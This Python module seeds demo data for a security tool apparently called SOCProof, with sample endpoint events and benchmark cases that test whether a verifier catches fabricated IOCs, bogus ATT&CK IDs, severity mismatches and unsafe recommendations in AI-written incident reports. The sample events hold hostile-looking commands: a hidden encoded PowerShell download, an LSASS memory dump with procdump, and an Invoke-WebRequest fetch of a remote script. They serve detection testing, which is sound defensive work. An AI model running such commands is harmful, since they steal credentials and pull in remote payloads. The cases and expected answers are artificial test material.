from __future__ import annotations
import json
from sqlalchemy.orm import Session
from sqlalchemy import select, func
from backend.app.models.entities import Analysis, BenchmarkSuite, BenchmarkCase, AttackSnapshot
from backend.app.services.ingestion import build_canonical_payload
from backend.app.services.benchmarks import compute_suite_sha256
from backend.app.integrations.attack.loader import get_attack_reference
from backend.app.core.utils import sha256_text


DEMO_EVENTS = [
    {
        "title": "Suspicious PowerShell download (demo)",
        "notes": "Demo event with encoded PowerShell and outbound URL.",
        "event": {
            "event_id": "evt-demo-001",
            "timestamp": "2026-12-21T10:15:00Z",
            "host": "FIN-WKS-01",
            "user": "alice",
            "process_name": "powershell.exe",
            "command_line": "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcA",
            "destination_ip": "198.51.100.20",
            "destination_port": 443,
            "url": "https://198.51.100.20/payload.ps1"
        }
    },
    {
        "title": "Possible credential dumping (demo)",
        "notes": "Demo event indicating LSASS access.",
        "event": {
            "event_id": "evt-demo-002",
            "timestamp": "2026-12-21T11:05:00Z",
            "host": "DC-01",
            "user": "SYSTEM",
            "process_name": "procdump.exe",
            "command_line": "procdump.exe -ma lsass.exe lsass.dmp",
            "source_ip": "10.0.0.5",
            "destination_ip": "10.0.0.10"
        }
    },
    {
        "title": "Benign admin activity (demo)",
        "notes": "Clean control example.",
        "event": {
            "event_id": "evt-demo-003",
            "timestamp": "2026-12-21T09:00:00Z",
            "host": "IT-WKS-02",
            "user": "admin",
            "process_name": "gpupdate.exe",
            "command_line": "gpupdate /force",
            "destination_ip": "10.0.0.1"
        }
    },
]


def seed_demo_data(db: Session) -> None:
    # Seed analyses if none
    count = db.execute(select(func.count()).select_from(Analysis)).scalar() or 0
    if count == 0:
        for item in DEMO_EVENTS:
            raw = json.dumps(item["event"], ensure_ascii=False, indent=2)
            canonical = build_canonical_payload([item["event"]], "json")
            db.add(Analysis(
                title=item["title"],
                source_type="json",
                raw_input=raw,
                canonical_event=canonical,
                input_hash=sha256_text(raw),
                status="ready",
                notes=item["notes"],
            ))
        db.commit()

    # Seed benchmark suite
    suite_count = db.execute(select(func.count()).select_from(BenchmarkSuite)).scalar() or 0
    if suite_count == 0:
        suite = BenchmarkSuite(
            name="SOCProof Starter Benchmark",
            description="Curated starter suite covering IOC, ATT&CK mapping, severity, and clean controls. Uses deterministic mock/live model runs through the same verifier pipeline.",
            version="v1",
            frozen=True,
        )
        db.add(suite)
        db.commit()
        db.refresh(suite)

        cases = [
            {
                "case_key": "CASE-001",
                "title": "Supported PowerShell + network IOC",
                "category": "unsupported_ioc",
                "provenance": "curated",
                "input_event": DEMO_EVENTS[0]["event"],
                "expected": {"should_flag": False, "expected_any_of_categories": ["unsupported_ioc", "unknown_attack_id"], "provenance": "curated", "category": "clean_control"},
                "notes": "Clean/control case: core IOCs appear in evidence; verifier should not produce unsupported IOC/unknown ATT&CK flags.",
            },
            {
                "case_key": "CASE-002",
                "title": "Credential dumping evidence present",
                "category": "unsupported_claim",
                "provenance": "curated",
                "input_event": DEMO_EVENTS[1]["event"],
                "expected": {"should_flag": False, "expected_any_of_categories": ["unsupported_claim", "valid_but_unsupported_attack_id"], "provenance": "curated", "category": "clean_control"},
                "notes": "Control case for LSASS-related evidence.",
            },
            {
                "case_key": "CASE-003",
                "title": "Benign admin event (false positive control)",
                "category": "unsupported_claim",
                "provenance": "curated",
                "input_event": DEMO_EVENTS[2]["event"],
                "expected": {"should_flag": False, "expected_any_of_categories": ["unsupported_ioc", "unknown_attack_id", "unsupported_claim"], "provenance": "curated", "category": "clean_control"},
                "notes": "Benign control: verifier should avoid false-positive unsupported/contradicted findings.",
            },
            {
                "case_key": "CASE-004",
                "title": "Injected fake IOC should be flagged (simulated expectation)",
                "category": "unsupported_ioc",
                "provenance": "injected",
                "input_event": {
                    "event_id": "evt-demo-004",
                    "timestamp": "2026-12-21T12:00:00Z",
                    "host": "WKS-04",
                    "user": "bob",
                    "process_name": "cmd.exe",
                    "command_line": "cmd.exe /c whoami",
                    "destination_ip": "10.0.0.55"
                },
                "expected": {"should_flag": True, "expected_any_of_categories": ["unsupported_ioc", "fabricated_ioc"], "provenance": "injected", "category": "unsupported_ioc"},
                "notes": "Injected test: if model invents IOCs not in event, verifier should flag unsupported IOC. Outcome depends on model output; useful for live-model runs.",
            },
            {
                "case_key": "CASE-005",
                "title": "Injected unknown ATT&CK ID should be flagged",
                "category": "unknown_attack_id",
                "provenance": "injected",
                "input_event": {
                    "event_id": "evt-demo-005",
                    "timestamp": "2026-12-21T12:10:00Z",
                    "host": "WKS-05",
                    "user": "carol",
                    "process_name": "powershell.exe",
                    "command_line": "powershell.exe -nop -w hidden -c \"Invoke-WebRequest http://198.51.100.44/a.ps1\"",
                    "destination_ip": "198.51.100.44",
                    "url": "http://198.51.100.44/a.ps1"
                },
                "expected": {"should_flag": True, "expected_any_of_categories": ["unknown_attack_id", "valid_but_unsupported_attack_id"], "provenance": "injected", "category": "unknown_attack_id"},
                "notes": "Injected test for ATT&CK hallucination/unsupported mapping. Best evaluated with a real model; mock model may not trigger.",
            },
        ]

        for c in cases:
            db.add(BenchmarkCase(suite_id=suite.id, **c))
        db.commit()

    # Seed Controlled Verifier Challenge suite (if not present)
    challenge_exists = db.execute(
        select(BenchmarkSuite).where(BenchmarkSuite.name == "SOCProof Controlled Verifier Challenge")
    ).scalar_one_or_none()
    if not challenge_exists:
        challenge = BenchmarkSuite(
            name="SOCProof Controlled Verifier Challenge",
            description="Deterministic verifier challenge suite with seeded errors (fabricated IOC, unknown ATT&CK ID, unsupported ATT&CK mapping, severity mismatch, unsafe action) plus clean controls.",
            version="1.0",
            provenance_class="injected",
            dataset_source="socproof-curated-challenge",
            license="Apache-2.0",
            frozen=True,
        )
        db.add(challenge)
        db.commit()
        db.refresh(challenge)

        challenge_cases = [
            {
                "case_key": "CHAL-001",
                "title": "Injected fabricated IPv4 IOC",
                "category": "unsupported_ioc",
                "provenance": "injected",
                "case_kind": "controlled_injection",
                "language": "en",
                "input_event": DEMO_EVENTS[0]["event"],
                "injected_report": {
                    "schema_version": "1.0",
                    "incident_summary": "PowerShell contacted 203.0.113.99.",
                    "disposition": "true_positive",
                    "severity": "high",
                    "attack_techniques": [{"technique_id": "T1059.001", "technique_name": "PowerShell", "rationale": "Encoded command", "evidence_refs": ["event.process.command_line"]}],
                    "iocs": [{"type": "ipv4", "value": "203.0.113.99", "evidence_refs": ["event.network.destination_ip"]}],
                    "claims": [{"claim_id": "C1", "text": "PowerShell ran encoded command", "claim_type": "event_fact", "evidence_refs": ["event.process.command_line"]}],
                    "recommended_actions": [{"action_id": "A1", "action": "Review host logs", "rationale": "Triage", "impact": "low", "requires_human_approval": False}],
                    "limitations": [],
                },
                "expected": {"should_flag": True, "expected_any_of_categories": ["unsupported_ioc", "fabricated_ioc"], "provenance": "injected", "category": "unsupported_ioc"},
                "notes": "Seeded hallucinated IP 203.0.113.99 not present in event.",
            },
            {
                "case_key": "CHAL-002",
                "title": "Injected unknown ATT&CK technique ID",
                "category": "unknown_attack_id",
                "provenance": "injected",
                "case_kind": "controlled_injection",
                "language": "en",
                "input_event": DEMO_EVENTS[0]["event"],
                "injected_report": {
                    "schema_version": "1.0",
                    "incident_summary": "PowerShell activity mapped to nonexistent technique T9999.",
                    "disposition": "true_positive",
                    "severity": "medium",
                    "attack_techniques": [{"technique_id": "T9999", "technique_name": "Nonexistent Technique", "rationale": "Test", "evidence_refs": ["event.process.command_line"]}],
                    "iocs": [{"type": "ipv4", "value": "198.51.100.20", "evidence_refs": ["event.network.destination_ip"]}],
                    "claims": [{"claim_id": "C1", "text": "PowerShell executed on FIN-WKS-01", "claim_type": "event_fact", "evidence_refs": ["event.host.name"]}],
                    "recommended_actions": [],
                    "limitations": [],
                },
                "expected": {"should_flag": True, "expected_any_of_categories": ["unknown_attack_id"], "provenance": "injected", "category": "unknown_attack_id"},
                "notes": "Seeded non-existent ATT&CK ID T9999.",
            },
            {
                "case_key": "CHAL-003",
                "title": "Valid ATT&CK ID without behavioral support",
                "category": "valid_but_unsupported_attack_id",
                "provenance": "injected",
                "case_kind": "controlled_injection",
                "language": "en",
                "input_event": DEMO_EVENTS[2]["event"],
                "injected_report": {
                    "schema_version": "1.0",
                    "incident_summary": "Benign gpupdate mapped to ransomware encryption T1486.",
                    "disposition": "true_positive",
                    "severity": "medium",
                    "attack_techniques": [{"technique_id": "T1486", "technique_name": "Data Encrypted for Impact", "rationale": "Unfounded claim", "evidence_refs": []}],
                    "iocs": [],
                    "claims": [{"claim_id": "C1", "text": "gpupdate ran on IT-WKS-02", "claim_type": "event_fact", "evidence_refs": ["event.process.name"]}],
                    "recommended_actions": [],
                    "limitations": [],
                },
                "expected": {"should_flag": True, "expected_any_of_categories": ["valid_but_unsupported_attack_id"], "provenance": "injected", "category": "valid_but_unsupported_attack_id"},
                "notes": "T1486 exists in ATT&CK v20.1 but gpupdate event has no encryption/ransomware signals.",
            },
            {
                "case_key": "CHAL-004",
                "title": "Severity mismatch (low on LSASS credential dump)",
                "category": "severity_mismatch",
                "provenance": "injected",
                "case_kind": "controlled_injection",
                "language": "en",
                "input_event": DEMO_EVENTS[1]["event"],
                "injected_report": {
                    "schema_version": "1.0",
                    "incident_summary": "LSASS dump via procdump marked low severity.",
                    "disposition": "true_positive",
                    "severity": "low",
                    "attack_techniques": [{"technique_id": "T1003.001", "technique_name": "LSASS Memory", "rationale": "procdump lsass", "evidence_refs": ["event.process.command_line"]}],
                    "iocs": [],
                    "claims": [{"claim_id": "C1", "text": "procdump accessed lsass.exe", "claim_type": "event_fact", "evidence_refs": ["event.process.command_line"]}],
                    "recommended_actions": [],
                    "limitations": [],
                },
                "expected": {"should_flag": True, "expected_any_of_categories": ["severity_mismatch"], "provenance": "injected", "category": "severity_mismatch"},
                "notes": "Seeded severity under-reporting on LSASS dump.",
            },
            {
                "case_key": "CHAL-005",
                "title": "Unsafe containment action marked low impact",
                "category": "unsupported_recommendation",
                "provenance": "injected",
                "case_kind": "controlled_injection",
                "language": "en",
                "input_event": DEMO_EVENTS[0]["event"],
                "injected_report": {
                    "schema_version": "1.0",
                    "incident_summary": "Recommends wiping host while claiming low impact.",
                    "disposition": "true_positive",
                    "severity": "medium",
                    "attack_techniques": [{"technique_id": "T1059.001", "technique_name": "PowerShell", "rationale": "PowerShell observed", "evidence_refs": ["event.process.command_line"]}],
                    "iocs": [],
                    "claims": [],
                    "recommended_actions": [{"action_id": "A1", "action": "Isolate and wipe the endpoint immediately", "rationale": "Stop attack", "impact": "low", "requires_human_approval": False}],
                    "limitations": [],
                },
                "expected": {"should_flag": True, "expected_any_of_categories": ["high_impact_action_requires_approval", "unsupported_recommendation"], "provenance": "injected", "category": "unsafe_recommendation"},
                "notes": "Model labeled destructive action as low impact without approval.",
            },
            {
                "case_key": "CHAL-006",
                "title": "Clean control report (all evidence grounded)",
                "category": "clean_control",
                "provenance": "curated",
                "case_kind": "clean_control",
                "language": "en",
                "input_event": DEMO_EVENTS[0]["event"],
                "injected_report": {
                    "schema_version": "1.0",
                    "incident_summary": "Encoded PowerShell and outbound connection to 198.51.100.20.",
                    "disposition": "true_positive",
                    "severity": "medium",
                    "attack_techniques": [{"technique_id": "T1059.001", "technique_name": "PowerShell", "rationale": "EncodedCommand observed", "evidence_refs": ["event.process.command_line"]}],
                    "iocs": [{"type": "ipv4", "value": "198.51.100.20", "evidence_refs": ["event.network.destination_ip"]}],
                    "claims": [{"claim_id": "C1", "text": "PowerShell ran on FIN-WKS-01", "claim_type": "event_fact", "evidence_refs": ["event.process.name"]}],
                    "recommended_actions": [{"action_id": "A1", "action": "Investigate FIN-WKS-01 telemetry", "rationale": "Confirm intent", "impact": "low", "requires_human_approval": False}],
                    "limitations": ["Single event only."],
                },
                "expected": {"should_flag": False, "provenance": "curated", "category": "clean_control"},
                "notes": "Clean control: all IOCs, techniques, claims, severity, and actions are grounded.",
            },
        ]
        objs = [BenchmarkCase(suite_id=challenge.id, **c) for c in challenge_cases]
        for o in objs:
            db.add(o)
        db.flush()
        challenge.suite_sha256 = compute_suite_sha256(objs)
        db.commit()

    # Sync default ATT&CK snapshot metadata into DB
    attack_ref = get_attack_reference()
    if attack_ref.loaded:
        existing_snap = db.execute(
            select(AttackSnapshot).where(AttackSnapshot.version == attack_ref.version)
        ).scalar_one_or_none()
        if not existing_snap:
            raw_snap = attack_ref.path.read_text(encoding="utf-8-sig")
            db.add(AttackSnapshot(
                domain=attack_ref.domain,
                version=attack_ref.version,
                source=attack_ref.source,
                sha256=sha256_text(raw_snap),
                is_default=True,
                object_count=len(attack_ref.techniques),
            ))
            db.commit()
